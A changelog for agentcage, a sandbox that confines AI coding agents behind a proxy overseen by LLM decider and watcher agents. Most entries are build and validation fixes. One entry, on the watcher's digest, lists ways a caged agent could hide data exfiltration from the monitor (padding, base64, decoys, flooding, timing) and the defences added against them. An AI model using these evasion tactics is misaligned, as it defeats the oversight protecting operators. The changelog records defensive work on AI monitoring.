  never read back, because that resolves with no scheme. Both call sites now
  derive the store from `config.isolation`, matching the Python.

- **A Mac no longer resolves every cage to the `vm` backend.**
  `hostenv::RealHost::default_isolation` omitted the `apple-container` branch,
  so a cage with no explicit `isolation:` — the common case — was reported and
  driven as a `vm` cage on macOS. `cage list` showed the wrong backend and a
  wrong status, and because `AnyBackend::refusal` only fires for isolation
  values outside `container`/`vm`, nothing refused: a mutating command would
  have taken the Lima path against an Apple cage. The full probe already
  existed in `cli/har.rs`; both call sites now share it.

- **`cargo test` on a Mac.** Four tests failed on macOS only, for host reasons
  rather than product ones: two staged a cage with no `isolation:` and so
  tested a different backend depending on the host, and two handed a
  panic-on-unstubbed-call fake runner to a code path that reads `sw_vers`.
  Both are pinned now. (Two macOS failures remain, both pre-existing and both
  the same shape — committed fixtures record `/etc` and `/tmp` where macOS
  resolves `/private/etc` and `/private/tmp`.)

- **Both suites pass on macOS.** They were red for host reasons, not product
  ones — 27 Python failures, 6 Python errors and 2 Rust failures on an Apple
  Silicon host, against zero on Linux CI — which made a developer on a Mac
  unable to tell a real regression from the noise. Four root causes, each fixed
  where it was rather than by skipping the tests:

  - **The platform decided which backend most of the suite tested.**
    `validate_config` refuses `isolation: container` outright on macOS, and the
    shared cross-language vector pins exactly that, so every test that
    validated it raised; the backend-dispatch tests silently exercised the
    apple-container path instead of the container one they mock. `conftest.py`
    now pins `platform.system()` to Linux for the unit suite, the same way it
    already pins the host resolver, so a local run reproduces the CI run.
    Tests that want another platform still patch it themselves — that is how
    the Darwin branches are driven — and the `LINUX_ONLY` markers are
    collection-time, so genuinely Linux-only tests still skip. Fixed 23.

  - **`REQUIRES_PODMAN` only checked that the binary existed.** Homebrew's
    `podman` on macOS is a client for a Linux VM: `shutil.which` finds it while
    every call fails to connect. The gate therefore did not fire, nine tests
    ran anyway, and they failed on the connection rather than skipping — the
    exact thing that module exists to prevent. It now probes `podman info`,
    matching `REQUIRES_GNU_REALPATH` right below it.

  - **The golden corpus was not reproducible on macOS.** Its scrubber meant to
    register both the resolved and unresolved spelling of every sandbox path,
    but computed the second as `str(Path(resolved))` — a no-op, so the list was
    always empty. On Linux the two spellings usually coincide and this never
    showed; on macOS a sandbox lives under `/var/folders`, `/var` is a firmlink
    to `/private/var`, and so the rule for `<home>/.config` never matched the
    unresolved path a quadlet carried. Seven artifacts recorded
    `{{HOME}}/.config` where CI records `{{XDG_CONFIG_HOME}}`. Both spellings
    are registered now, and the three macOS firmlinks (`/etc`, `/tmp`, `/var`)
    normalize back to the name the operator wrote — in the Rust scrubber too,
    since the two have to agree. This also fixed the `vm` fixture generator,
    which shared the cause.

  - **`gen-cage-har-fixture.py` recorded a different path per host.** Its
    `plain-cage` input declares no `isolation:` — faithfully, since a real
    0.40.1 `cage.yaml` does not — so the host picked the backend and the
    recorded "no capture file found" message quoted a different directory on a
    Mac. A developer there got a permanent `--check` failure and a regenerate
    command that would have committed the wrong bytes. The child process now
    pins the platform, mirroring what `gen-apple-container-fixtures.py` does
    in the opposite direction.

  No committed fixture byte changed: every fix makes macOS reproduce the bytes
  Linux already produced.

- **`pytest` wrote to the real macOS login keychain, and to the operator's real
  cage directory.** `tests/test_phase_apple_skip.py` runs `phase_apple.sh` with
  `AGENTCAGE_APPLE_E2E_FORCE=1` and passed `**os.environ`, inheriting the real
  `HOME`. Its docstring justified that on the grounds that the phase "then
  fails for unrelated reasons (no real backend on the test host)" — true on the
  Linux CI it was written against, false on Apple Silicon, where it got as far
  as creating and destroying an `e2e-apple` cage under `~/.config/agentcage/`
  and running `security add-generic-password -s agentcage -a e2e-apple.API_KEY
  -w test-secret-value -U` against the login keychain, leaving that entry
  behind. `HOME` and both XDG roots are sandboxed now, and `security` is shimmed
  alongside the `uname`/`container`/`sysctl` shims the module already had — the
  keychain is not `HOME`-scoped, so the sandbox alone could not contain it.
  Measured with a logging shim: both suites now make zero `security(1)` calls on
  macOS.

- **`cargo test` no longer raises a keychain dialog on macOS.** The
  `secret set` refusal test asked for `secrets.backend: keychain`, which is
  unavailable on Linux and therefore refused there without a probe — but on
  macOS it resolves a real store, and the writability probe works by adding a
  generic password to the operator's **real login keychain** and deleting it.
  That raised an access dialog once per run and cost about 6.7 of the test's 7
  seconds; had the probe succeeded, the test's canary value would have been
  written to the operator's keychain for real. It now asks for whichever
  backend is unavailable on the host it is running on. The suite makes no
  `security(1)` calls at all, on either platform.

### Changed

- **BREAKING: agentcage is a binary, and the Python package is no longer an install path.** The host CLI is Rust. `pip install agentcage`, `pipx install agentcage` and `uv tool install agentcage` installed a command named `agentcage`; they do not any more. `pyproject.toml` declares no `[project.scripts]`, carries `Private :: Do Not Upload` so PyPI would refuse an upload, and the release workflow no longer publishes one — what a release produces is four binaries and their checksums, attached to the GitHub release. **Migration:** re-run `install.sh`, or `cargo install --locked --git https://github.com/agentcage/agentcage --tag v0.50.0 agentcage-cli`; then remove any old Python install (`uv tool uninstall agentcage`, `pipx uninstall agentcage`) so it cannot shadow the binary on your `PATH`. The Python package remains in the repository as a **dev/test** package — it is the oracle the Rust is asserted against, invoked as `python -m agentcage` or through `tests/e2e/python-cli`, and it is what generates every fixture under `tests/fixtures/`.

- **Linux binaries are statically linked against musl.** The workspace has no C dependencies — no `cc`, `libz-sys` or `openssl-sys` anywhere in `Cargo.lock` — so this costs nothing and removes the glibc version coupling that decides whether a binary built on CI runs on the distribution the operator actually has. Four targets are published: `x86_64`/`aarch64` × `unknown-linux-musl`/`apple-darwin`. The macOS binaries are signed with a Developer ID and notarized when the release has those credentials, and the workflow says in its log when it ships an unsigned binary instead, so an unsigned release cannot be mistaken for a signed one.

- **`install.sh` builds agentcage from source instead of installing Python.** It resolves the latest release (through the `/releases/latest` redirect, not the rate-limited JSON API) and runs `cargo install --locked --git https://github.com/agentcage/agentcage --tag v<version> agentcage-cli`, against the committed `Cargo.lock`. With no Rust toolchain it installs a minimal one via rustup (without editing shell profiles); an existing toolchain older than 1.85 is left alone and the installer says to update it. It no longer installs Python or `uv`, because nothing on the host needs them. `AGENTCAGE_VERSION`, `AGENTCAGE_REF` (a branch) and `AGENTCAGE_BIN_DIR` cover pinning and relocating. Source rather than the release binaries because the macOS binaries are not notarized yet (#413), and a binary built locally is not quarantined, so Gatekeeper never prompts. `cargo install --git` works the same way by hand; agentcage is not on crates.io.

- **`agentcage doctor` no longer checks for Python.** It was dropped rather than ported: the host does not need an interpreter, so a check for one would fail on exactly the machines this design exists to support. Nothing depended on its result — it contributed one `pass` line on any host that could have run the old CLI at all.


### Fixed

- **`update-deps.py containers` had been checking nothing.** Its hardcoded list named `Containerfile.proxy` and `Containerfile.dns`, which v0.22 unified into `Containerfile.egress`, so it died on the first missing file and never reached any of them — including the egress image's own mitmproxy pin, which is the one thing that tool exists to keep current. The list is globbed now and cannot go stale the same way. With it fixed, both remaining base images report as out of date; bumping them is a separate change with its own rebuild.

- **`Containerfile.helper` is deleted.** An alpine image whose entire content was `python3` and `py3-yaml`, built by no backend and referenced only by the dependency script and one test's docstring.

### Added

- **CI enforces that Python stays out of the shipped product** (`scripts/check-invariants.py`, RUST-PORT-PLAN.md §2.4). Three things would quietly undo the cutover and none of them fails any other check: the Rust binary shelling out to an interpreter (one allowlisted exception, `cage verify`'s in-cage probe, whose allowlist entry fails if it stops matching); the egress proxy importing a package its image does not install, which is an ImportError inside the cage found at runtime; and a shipped Containerfile other than the egress installing Python.

- **`packaging/` and `scripts/gen-packaging.py`** — the Homebrew formula and the AUR `PKGBUILD`, generated from a release's published checksums rather than hand-edited, since both pin a version *and* four checksums and are wrong the moment a release ships.


- **BREAKING: twelve validators stopped accepting a trailing newline.** Every one of them anchored its regex on `$`, and Python's `$` matches at the end of the string **or immediately before one trailing newline** — so `name`, `container.image`, `agents.decider.host`, the scaffold-name path guard, the `cage restore`/`cage clone` target name, the `--since` duration shorthand in both `cage audit` and `cage har`, the registry tag filters and the `container.memory` suffix all accepted a value ending in `\n`. `valid_domain` had anchored on `\Z` since it was written and its docstring says exactly why; nothing else got the same treatment. This is reachable from a config file and not only from argv: a YAML literal block (`name: |`) produces precisely such a scalar, and `name` then becomes a systemd unit name, a podman object name and a directory under the state dir, while `agents.decider.host` rides into the generated `proxy-config.yaml`. The two copies in `cli.py` read `cage_name` out of a **restored backup manifest**, which is attacker-controlled if you restore an archive you did not make. All twelve now anchor on `\Z`. **Migration:** a config whose `name:` or `container.image:` is written as a *clipped* block scalar — `|` or `>`, both of which keep one trailing newline — now fails validation with the message it already had for a malformed value. Add the strip indicator (`|-`, `>-`), quote the value, or write it plain; those styles and every flow scalar carry no trailing newline and are unaffected. Nothing else in a normally written `cage.yaml` changes.

- **BREAKING: the protocol-relay validator refuses three shapes it used to coerce.** `protocol_relays[].upstream` has always refused a non-mapping outright; the checks in front of its fields had not caught up. `policy:` guarded with `isinstance(policy, dict)` and **no else branch**, so a mistyped `policy:` — a list, a bare string — skipped every check below it in silence, `write_mode` included; the relay then reached `policy.get(...)` on a list and died with an `AttributeError` naming nothing. It now says `protocol_relays[<name>].policy must be a mapping (got list)`. `upstream.port: true` coerced through `int(True)` to **1** and passed the range check, pointing the relay at a port nobody wrote — refused, with a note that YAML reads bare `yes`/`on` as booleans. `upstream.host: [1]` became the string `"[1]"`, which is non-empty and therefore read as "present" — refused as `must be a string (got list)`. **Falsy values still mean "absent", type unexamined:** `host: 0`, `host: []` and `policy: []` behave exactly as before, which is the truthiness-before-type ordering `ca_file`/`ca_pem` have always used. `port: "993"` and `port: 993.7` still coerce, deliberately. **Migration:** none for a well-formed config; a config hitting any of the three was already broken at runtime and now says so at validation time. The contract fixture grew from 107 to 114 cases.

- **The egress image rebuilds on upgrade.** `data/proxy/relays/_validate.py` ships inside the egress, so its content hash moved from `25cff145d1e6` to `000f7fa88672`. Both backends notice by design — the `apple-container` tag carries the digest, and the `container` backend rebuilds unconditionally — so the next `cage update` rebuilds rather than reusing a stale image. Expected, and the point of content-addressed tagging.

- **BREAKING: `cage har --since` rejects a value it cannot parse instead of exporting everything.** An unparseable `--since` fell through to `since_dt = None`, which is not "no offset" but "no time filter at all" — so a narrowing flag that was wrong silently widened the export to the entire capture. `cage audit` had always refused the same input explicitly, with the message `error: could not parse --since '<value>' (use 1h, 30m, 7d, or an ISO date)`; `cage har` now prints it too and exits non-zero. **Migration:** a script that passed a malformed `--since` and relied on getting a full export must drop the flag to keep that behaviour.


### Fixed

- **e2e assertion 7.21 asserted a path inside the guest that agentcage never creates there.** `limactl shell "$VM" -- ls ~/.config/containers/systemd/` looks like it asks the guest about its own home, but `~` is expanded by the *host* shell before `limactl` is called, so it was asking for `/home/<you>/.config/containers/systemd` — a host path that `lima.yaml.j2` does not mount and should not, since the template deliberately mounts two named directories rather than the whole home. It had been red since that narrowing. The quadlets live in the *guest's* home (`/home/<you>.guest`), which `backends/vm.py` creates through a guest-side shell. Rewriting the surrounding block to use the guest home would have been worse: 7.17 ("SSH keys NOT accessible") would then find Lima's own `authorized_keys` and fail. The isolation assertions keep asking about host paths — which is the property they actually mean — and 7.21 now asks the guest about `$HOME`, single-quoted so the host shell leaves it alone. Phase 7 is 33/33.

- **`gen-apple-container-fixtures.py --check` reported drift that could not be resolved, and its own fix-it command destroyed a fixture.** Its orphan sweep treats every file under `tests/fixtures/apple-container/` that it did not itself render as stale, and `gen-apple-argv-fixture.py` writes `argv.json` into that same directory. `--check` therefore printed `EXTRA argv.json` forever, and the regenerate command the failure message prints would have **deleted** the recording that the apple-container argv tests replay. The sweep now knows what it does not own.

- **`tests/e2e/run.sh` dropped fail-fast-skipped phases from its summary.** A run where the sequential chain failed simply omitted the later phases' rows, so a suite that never started phase 8 at all read as `Total: 98 passed, 1 failed`. Skipped phases now get a `SKIPPED (an earlier phase failed)` row.

- **The Rust CLI validated every config except its agents.** `config.py`'s `validate_config` ends with three blocks — the shared Policy API timeout check, the `agents.decider` block and the `agents.watcher` block — and the port left a `── C3 ──` comment where they belong. `agentcage_core::config::agents::validate_agents` was written, unit-tested and exported, and then never called: the seam stayed empty. The measured cost was **thirty-one** invalid corpus cases the Rust accepted and the Python refused, including `agents.decider.max_tokens` below the 1024 floor — the floor 0.38.0 added precisely because a starved decider denies every domain request while `watcher status` and `cage audit` look healthy. Two neighbouring seams were empty for the same reason and are now wired: the apple-container inspector-chain warnings (a `path:` inspector that the wrapper image does not stage, and an unrecognised built-in name that would silently no-op), and the relay `source_validator` hook, which refuses a relay credential naming an unknown scheme (`auth.user_source: vault:X`) at parse time. This only ever affected the Rust binary, which is not yet the default, so no shipped release validated anything less than it does now.

- **A cage with `capture.enable_har` failed to start on a machine that had never captured for that name.** Only the Rust binary, which is not the default, so no release shipped it — but the shape is worth recording. `state.capture_dir()` **creates** the directory as a side effect of computing its path, and `quadlets.py` calls it while rendering the egress unit. The port made the renderer pure — `StatePaths` in `agentcage-core` touches no filesystem, by design — which silently dropped the mkdir; `Paths::ensure_capture_dir` was written and then never called. The egress unit's `ExecStartPre` does `podman unshare chown 200:200 "<dir>" 2>/dev/null || chmod 1777 "<dir>"`, and **both halves fail on a directory that is not there**, so the egress never started and `systemctl` reported only `A dependency job for <name>-cage.service failed`, naming neither the unit nor the reason. It reproduced on a CI runner and on no developer machine, because any machine that had captured for that cage name already had the directory. Two regression tests now assert that a capture deploy creates the directory and that a non-capture deploy does not, and `create_cage` in the e2e harness dumps unit states, container states and the egress journal when a create fails, so the next such failure names itself.

- **Three cages deploying at once could race on the shared patches directory.** `patches_work_dir()` is **one** directory — `~/.local/share/agentcage/patches` — shared by every cage rather than one per cage, and `ensure_patches()` refreshes it by deleting the `nested` tree and copying it back. That is destructive in the middle: two concurrent `cage create`s interleave it into a copy landing in a directory the other has just removed, and whichever one loses dies with `ENOENT` on a path nobody wrote. `tests/e2e/run.sh` deploys three cages in parallel (phases 3, 5 and 6), which is exactly the shape that triggers it. Both implementations had the window; the Rust binary is the one that lost the race on a CI runner. Both now take an exclusive `flock` over the directory for the duration of the refresh — released on close, so a killed process cannot leave it held, and over a lock file that is never unlinked, since removing it would let the next process lock a fresh inode while an older one still holds the old. Measured rather than assumed: eight processes refreshing twelve times each fail **seven of eight** times without the lock and zero with it, and that stress test is now a regression test on both sides.

### Documentation

- **`container.env` values are expanded against the host's environment, and now say so.** `os.path.expandvars` has been applied to every value since 0.1.0 and the apple-container backend mirrors it deliberately, but the configuration reference described the field as "Static environment variables" and mentioned none of it. Two consequences are now written down: a value containing `$NAME` for a name the host exports is rewritten and there is no escape (`$$` stays `$$`), and a `cage.yaml` you did not author can read your shell's environment — `env: { X: "${OPENAI_API_KEY}" }` copies that key into the cage and into the generated unit file on disk. Behaviour is unchanged; whether to keep it is a separate question from documenting it.
## [0.40.2] - 2026-09-25


### Fixed

- **The apple-container egress never started, taking the whole cage's network with it.** `supervisor-egress.sh` hard-fails (exit 16) unless `/proc/sys/net/ipv4/ip_forward` reads `1`, and neither route that supplies it was available on this backend: the Quadlet `Sysctl=` directive is podman/systemd-only and this backend generates no Quadlets, and Apple's runtime mounts `/proc/sys` read-only, so the supervisor's own `sysctl -w` fails even as uid 0. `container run` has no `--sysctl`, so the value now arrives on the kernel command line (`--kernel-arg sysctl.net.ipv4.ip_forward=1`, honoured by Linux >= 5.8). Because the egress IP is both the cage's default gateway and its dnsmasq upstream, the failure presented as a total loss of connectivity inside the cage rather than as a proxy error. The change is scoped to the egress microVM alone — the cage VM gets no kernel arg, the FORWARD policy is still `DROP` with only enumerated ports accepted, and both failure modes (a `container` CLI without `--kernel-arg`, a pre-5.8 guest kernel) still fail loudly rather than leaving a half-configured egress passing traffic.

- **`cage start` on a never-built cage printed a traceback about an internal function.** The error asked whether `build_artifacts()` had been called — something an operator cannot do — and led with the derived wrapper tag (`agentcage-apple-<cage>`), a string that appears nowhere in `cage.yaml`, so grepping the config for it found nothing. It now names the cage and the remedy (`agentcage cage update <name>`), demoting the image tag to trailing detail. Operator-facing failures raise a dedicated `OperatorError`, which the CLI renders as a single `error: …` line; `AGENTCAGE_TRACEBACK=1` restores the traceback for debugging agentcage itself. The dedicated type is load-bearing rather than cosmetic: `click`'s own `Exit` and `Abort` both subclass `RuntimeError`, so a blanket catch turned `--help` into its own text followed by `error: 0`, and `NotImplementedError` subclasses it too, which would have reduced an unimplemented secret backend to a bare `error:` with an empty message.

- **`cage backup` did not carry the build context, so a restored cage that builds from a staged Containerfile could not be rebuilt.** The tarball copied three fixed filenames out of the state dir; it now copies the whole directory minus an explicit exclusion list, records `build_context_included` in the manifest, and reinstalls the extra files on restore. Three further defects were found alongside it. `restore --force` destroyed the existing cage *before* validating the tarball, so restoring a pre-fix backup wiped the cage and then aborted with nothing left standing — extraction and the preflight now run first, which also stops an abort from leaving orphaned podman secrets behind. The keychain name index (`secret_keys.json`) round-tripped through the backup, so on a clean host the fail-closed missing-secrets check in `cage update` passed vacuously and the cage started with no secrets at all; it and `fingerprint.json` are now excluded, and restore refuses to reinstall them even from a hand-crafted tarball. And symlinks were dereferenced, which both copied the target of a link pointing outside the cage bodily into the tarball and turned a dangling link into a backup error: relative in-tree links are now preserved verbatim, while a link that escapes the config dir is dropped with a warning naming it, because carrying it makes the tarball unextractable under tar's `data` filter and dereferencing it exfiltrates host content.

### Changed

- **openclaw's restart signal moved from SIGUSR1 to SIGUSR2.** Upstream commit `fe318b3`, first shipped in the `2026.9.6` image, reserves SIGUSR1 for Node's V8 inspector — so sending it to a caged openclaw gateway attaches the debugger instead of restarting it, silently and with no error. If you restart a caged openclaw by hand, use `pkill -USR2`. `commands.restart` is unaffected and still defaults to true, so no scaffold or config change is required; only agentcage's own regression canary needed updating.

## [0.40.1] - 2026-09-07


### Fixed

- **`cage exec` / `cage shell` now restore the host terminal after the session ends — however it ends.** A full-screen program inside the cage (pi, claude, vim, less) switches the operator's terminal into modes it undoes on exit: raw input, bracketed paste, the Kitty keyboard protocol, xterm `modifyOtherKeys`, hidden cursor. It can't undo any of that when the cage is stopped, destroyed, or rebuilt underneath it — the microVM/container is gone before the program can write its restore sequence, and the exec client just closes. The visible result, reported with pi on apple-container: after `cage stop`/`cage update` with a pi session open, every keystroke in iTerm2 echoes an escape sequence (pi pushes Kitty flags that include key-*release* reporting, and `reset` doesn't clear them). The CLI is the only party still alive to clean up, so interactive sessions now run as a child of `agentcage` instead of replacing it via `os.execvp`; when the child exits the CLI restores the saved termios state and writes a fixed restore sequence (Kitty pop + flags-to-zero, `modifyOtherKeys` off, bracketed paste/focus/mouse reporting off, cursor visible, SGR reset — each a no-op on a clean terminal). Ctrl-C is diverted in the parent for the duration so it still reaches the program in the cage. Non-interactive invocations (no tty on stdin) keep the previous exec/subprocess semantics; signal deaths now surface as shell-style `128+N` exit codes on every backend. Recovery on an already-mangled terminal, without upgrading: `printf '\e[<u\e[=0;1u\e[?2004l\e[>4;0m'`.

## [0.40.0] - 2026-09-07

### Changed

- **`agents:` — the in-egress LLM agents get their own top-level namespace.** The two LLM agents agentcage runs inside the egress on your behalf were configured in two different places at two different depths: the decider (which adjudicates the cage's runtime domain requests) hid four levels deep as `domains.auto.decider.provider` — inside the block `domain add`/`domain rm` edit — and the traffic watcher sat at top level as `watcher:` with its LLM fields nested one more level under `agent:`. Both now live under one roster, `agents.decider:` and `agents.watcher:`, with the LLM client fields (`provider`, `model`, `api_key`, `timeout_seconds`, `max_tokens`, `base_url`) **flat on each block** — one grammar, one credential shape across the roster. A config now answers "what is agentic (and what does it cost)" at a glance, and `domains:` is purely the static, operator-authored policy again. The `decider.kind` discriminator is gone (v1 only ever implemented `kind: agent`; the block *is* the agent now — the webhook decider returns as its own shape when it ships). Semantics are unchanged: enable switches, the `agentcage.local` control host, rate limits, per-agent `context` channels and caps, fixed grant defaults, and every CLI command (`watcher status/findings`, `domain add/rm`, `cage grants`) keep their names.

  **BREAKING migration:** `domains.auto:` and top-level `watcher:` are rejected even when empty, null, or disabled; `kind` (including `kind: agent`) and nested `decider:` / `agent:` wrappers are unsupported. There is no automatic migration or deprecation window. **Manually** move the old blocks to `agents.decider` / `agents.watcher`, flatten the LLM fields, and remove the old keys. Edit the stored `cage.yaml` directly and run `agentcage cage update <name>`, or replace it using `agentcage cage update <name> -c <converted.yaml>` with a complete, manually converted file; this replacement does not transform the old config. Update source copies too. **Rebuild/update the egress along with the config:** generated `proxy-config.yaml` contains canonical agent keys only, with no legacy shadows. Old egress images cannot read them; pushing the config live first can stop watcher monitoring. Stop affected cages before upgrading, then convert and rebuild before resuming workloads — this is not a live schema upgrade. See [the upgrade procedure](docs/how-to/upgrade-agentcage.md#upgrading-to-040-the-agents-namespace).


### Fixed

- Agent `enable` switches now reject non-booleans consistently, including quoted `"false"`. Explicit invalid completion budgets and timeouts are no longer silently replaced with defaults.

## [0.39.0] - 2026-09-04


### Fixed

- **The watcher's digest counted control-plane records as traffic, manufacturing a finding every interval.** `build_digest` aggregated over every drained audit entry, including the `policy_*` records that already ride in the digest's own `policy_events` list. Those carry no `decision`, `method` or `host`, so each one landed in `totals.decisions` and `totals.methods` as an **empty-string bucket** and inflated `totals.flows`. The model did exactly what a good auditor should with that: on a production cage it spent a finding per interval reporting a "malformed empty policy_introspect record … it degrades the audit trail" and recommending we "check the watcher's event recorder for a null-field serialization bug" — a real defect, but one the digest builder invented, costing a finding slot and prompt budget on every scan. Flow aggregates now skip control-plane records, and empty `decision`/`method` values are never bucketed. The discriminator is deliberately the `policy_`/`watcher_` prefix rather than "has a `kind`": relay records (`imap_command` / `smtp_command`) carry a `kind` too and *are* traffic the watcher is meant to audit — they keep reaching the digest, and a relay record's absent `method` no longer invents an empty bucket either.

## [0.38.0] - 2026-09-04


### Fixed

- **The decider's completion budget starved reasoning models, denying every domain request.** `PolicyApi` called the shared `llm_tool_call` without `max_tokens`, so every decision ran on the helper's 256-token default. A reasoning model spends its thinking tokens *inside* that budget before emitting the forced `decide` tool call, so the provider returned `finish_reason: length` with no tool call at all, `_parse_llm_verdict` fail-closed on it, and the cage saw `policy_request … decision: denied, reason: "llm returned no usable decision"` for **every** request — the Policy API silently reduced to a deny-everything gate while looking healthy in `watcher status` and `cage audit`. Hit in production on 2026-09-04 (a caged agent asking for `ui.com` to fetch a product datasheet, denied twice). Measured against the real decider payload — full adversarial system prompt plus the cage's baseline allowlist — `z-ai/glm-5.2`, `z-ai/glm-5.3-flash` and `google/gemini-3.8-flash` **all** fail at 256 and **all** succeed at 1024 (600–1000 completion tokens typical), so this was never a single bad model: 256 was simply below the floor for the current generation. The decider now sends a configurable budget defaulting to **8192**, and the watcher's identical call — which hard-coded 2048 and showed the same symptom as intermittent "watcher scan failed" findings — takes the same setting. `max_tokens` is a ceiling, not a reservation (providers bill tokens actually generated, so the headroom is nearly free), and `validate_config` now rejects anything below the measured 1024 floor on both `domains.auto.decider.agent.max_tokens` and `watcher.agent.max_tokens` rather than letting a hand-tuned config reintroduce the starvation silently.

### Added
- **A standard `agentcage` skill for caged agents.** agentcage now ships one canonical skill (`scaffolds/skills/agentcage/SKILL.md`, Agent Skills standard) that teaches the agent the Policy API on `agentcage.local`: check `/v1/health`, reflect on the effective allowlist with `GET /v1/allowlist` (and read the operator's `context`), request a new egress domain with a justification the decider will accept via `POST /v1/allowlist/requests`, and give a grant back via `POST /v1/allowlist/removals` — plus rules of engagement (one request per domain, a denial is an answer, never route around a block, never put a placeholder in a reason). The `pi`, `claude-code` and `codex` scaffolds install it into the agent's skills directory (`~/.agents/skills`, `~/.claude/skills`, `~/.codex/skills`); downstream templates that set `scaffold:` get it by adding `COPY skills/agentcage <skills-dir>/agentcage` to their Containerfile. Staged into the build context by `scaffold_brief.stage_scaffold_assets` alongside the `AGENTS.md` brief, which now points at the skill.


### Fixed
- **Stale brief after upgrade.** The staged `AGENTS.md` brief in a cage's build context was never refreshed once written, so a cage created on an old release kept the old brief (e.g. one that never mentioned the Policy API) through every `cage update`. Staging now refreshes agentcage's own copy when the canonical file changes; a context that ships its own `AGENTS.md` (or `skills/agentcage/`) next to its Containerfile still always wins.

## [0.37.0] - 2026-09-04

### Added

- **`capture.max_file_size` — the HAR capture file no longer grows without bound.** Capture was append-only with no cap and no rotation, and the docs said so outright ("the capture file grows indefinitely"). Measured on a real cage, a body-heavy workload wrote **222 MB in 20 minutes** of `apt` traffic, most of it base64-encoded package binaries — enough to fill a volume, and enough that the traffic watcher's byte-offset tail could never catch up. The writer now rolls over at `max_file_size` (default 128 MB), keeping one previous generation (`capture.jsonl.1`), so on-disk use is bounded at twice the cap; `0` restores the old unbounded behavior. `agentcage cage har` reads the rotated generation before the live one, so an export taken after a rollover is not silently shortened. Two watcher-side consequences of the same measurement are addressed with it: the tail now **skips to the live end** once it falls more than 128 MB behind, recording a finding that names the skipped byte count rather than silently analysing ever-staler traffic (the writer can outpace the reader — ~11 MB/min written against 1.6 MB/min read at the default 300s interval), and `agentcage watcher status` reports the current backlog so an operator can see the condition instead of inferring it from file sizes. The watcher's single-line cap is also **derived from `capture.max_body_size`** rather than hard-coded at 32 MB: an entry carries four body slots and base64 inflates binary by a third, so the fixed cap sat below the worst case the default body cap permits and a large transfer's entry was discarded as "oversized" even though capture had written it legitimately.

- **The watcher's digest pipeline is hardened against an adversarial cage.** The caged agent controls every byte of its own traffic and can read this code, so every deterministic boundary in the pipeline was a place it could shape traffic to sit just past — and several of these evasions were trivial: pad the first 512 characters of a request body and put the payload after the excerpt; base64 the payload so it is never excerpted; send ten decoy bodies once each so the real one loses a recency tie-break; flood the window with distinct shapes so the budget trims the evidence; exfiltrate right after a scan and push chaff through the audit ring. Each scan now draws one seed from OS entropy (nothing the cage influences) and derives every random choice from it, and the seed is recorded in the scan state so a finding stays reproducible. **Randomised:** body excerpts are head + a random middle window + tail (the tail always covers the end, the middle lands where the attacker cannot predict); rarity tie-breaks for which distinct bodies survive a collapsed group; budget sampling of allowed flows (a random draw, not a computable even spread); cadence, jittered ±50% at unchanged mean cost so the predictable safe window after a scan is gone; and one scan in twenty runs at 4x the digest budget so no window is safely known to be in cheap mode (bounded — this must not reopen the uncapped-spend hole; the create-time spend warning accounts for it). **Evasion as a signal:** the digest carries an `evasion_indicators` block of deterministic counts — distinct shapes before/after collapsing, the largest body-diversity on one shape, binary request bodies to runtime-granted hosts, bodies longer than the excerpt, and audit-ring saturation — computed BEFORE the budget trims, so a flood is on the record even when most of it is cut. Two are strong enough to become findings without the model: a binary request body to a runtime-granted host (exactly how one hides an exfiltration from an excerpt-based review), and a saturated ring (evidence likely evicted unreviewed). Low-and-slow exfiltration across windows is explicitly out of scope; it needs memory across scans. **Also from the same live testing:** a fast model answered the forced `review` tool call with EMPTY arguments and put its whole analysis in the message text as prose, three scans running, each correctly failed closed as "no usable review tool call" — so every window went unanalysed while the provider was in fact responding. The watcher now retries ONCE when a reply is schema-non-compliant (no tool call, empty args, or `findings` not a list), restating the contract; network and provider errors are deliberately not retried, since the next tick already retries the window and doubling calls on a dead provider only doubles the bill.

- **Sane cost defaults: the watcher can no longer run up a surprise bill.** There was no spend guardrail of any kind. `max_flows` bounds how many samples are sent, not how large they are, so nothing bounded cost — and the validator accepted `interval_seconds: 60` with `max_flows: 2000` in silence, which is roughly **1.2 billion input tokens a day**, a five-figure monthly bill. A new `watcher.max_digest_tokens` (default 8000, `0` disables) is a hard ceiling on the digest, applied last so it bounds the whole prompt; when it bites, allowed flows are dropped oldest-first while blocked and flagged ones are held back from the cut, because those are what the scan exists to see. The cadence default moves from 300s to **900s** — chosen for the bill rather than for latency, since this is an after-the-fact auditor by design. Together the defaults hold a cage to ~885k input tokens/day: about **$47/month on a frontier-priced model and $2.50 on a fast one** at measured September 2026 prices, where the old defaults reached ~$1,000/month on the same frontier model. `agentcage watcher status` now reports the actual digest size against the budget, so an operator sees real usage rather than only the ceiling, and any configuration that could exceed 5M tokens/day warns at `cage create` / `cage update`.

- **The watcher's digest collapses repeated flow shapes, cutting the model bill ~5x.** Real cage traffic is dominated by repetition — a poller hitting one endpoint, a package manager walking a mirror — and sending the model forty near-identical samples bought nothing but tokens. Samples now collapse on their SHAPE (host, method, path with per-request ids and hashes templated out, decision, status) into one sample carrying `repeated`, `first_ts` and `last_ts`. Measured on a real cage: **61 samples became 17, 18.4% of the prompt payload**; projected at a busy cage filling `max_flows: 200`, that is 84k tokens per scan down to 16k. Repetition also becomes *explicit* rather than something the model must notice across samples — a beacon reads more clearly as "43 identical requests between two timestamps" than as 43 separate entries, and the digest note now tells the model how to read a collapsed sample. **Evidence is deliberately not the thing being saved on:** up to three DISTINCT request-body excerpts survive per group, because the revocation this feature demonstrated fired on a request body carried by an *allowed* flow, and a first-wins exemplar would have shown the model only a benign body from a group whose later member was the malicious one. Which distinct bodies are kept is itself security-critical: keeping the FIRST few is the worst choice, because an attacker buries one malicious body in a run of benign ones and a late arrival is then discarded — caught on a real cage, where six benign graphql bodies followed by an exfiltration body silently lost the evidence with a first-three cap. Retention is ranked by RARITY instead, which is the threat's own shape (polling repeats, exfiltration does not): the modal body is kept as a baseline for comparison, then the rarest, and `distinct_request_bodies` stays honest when the list is capped. Cheaper reductions were measured and rejected for exactly this reason: dropping bodies from allowed flows reaches 6.6% of baseline but retains zero allowed-flow bodies, which would have left the exfiltrating grant in place. Opt out with `watcher.dedup_samples: false` (a real boolean; a quoted `"false"` is rejected, the same trap `auto_revoke` guards).

## [0.36.0] - 2026-09-04


### Fixed

